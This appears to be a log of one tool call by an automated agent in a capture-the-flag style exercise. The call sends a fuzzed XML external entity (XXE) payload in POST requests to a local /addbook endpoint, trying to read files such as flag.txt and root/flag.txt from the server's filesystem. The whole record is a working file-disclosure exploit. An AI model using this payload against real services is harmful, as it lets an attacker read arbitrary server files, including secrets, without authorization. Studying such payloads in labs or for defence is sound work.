# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"批量尝试常见 flag 文件路径","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":5,"form":{"xml":"\u003c?xml version=\"1.0\"?\u003e\u003c!DOCTYPE Book [\u003c!ENTITY xxe SYSTEM \"file:///{{params(path)}}\"\u003e]\u003e\u003cBook\u003e\u003cTitle\u003e\u0026xxe;\u003c/Title\u003e\u003cISBN\u003e123-4567890123\u003c/ISBN\u003e\u003cEditor\u003eE\u003c/Editor\u003e\u003cPublisher\u003eP\u003c/Publisher\u003e\u003cChapters\u003e\u003cChapter id=\"1\"\u003e\u003cTitle\u003eT\u003c/Title\u003e\u003cAuthor\u003eA\u003c/Author\u003e\u003cPages\u003e1\u003c/Pages\u003e\u003cContact\u003ea@b.c\u003c/Contact\u003e\u003c/Chapter\u003e\u003c/Chapters\u003e\u003c/Book\u003e"},"fuzztag":true,"max-requests":6,"method":"POST","url":"http://127.0.0.1:5000/addbook","variables":{"path":["flag.txt","flag","home/flag.txt","root/flag.txt","flag/flag.txt","tmp/flag.txt"]}},"identifier":"xxe_flag_paths"}
```

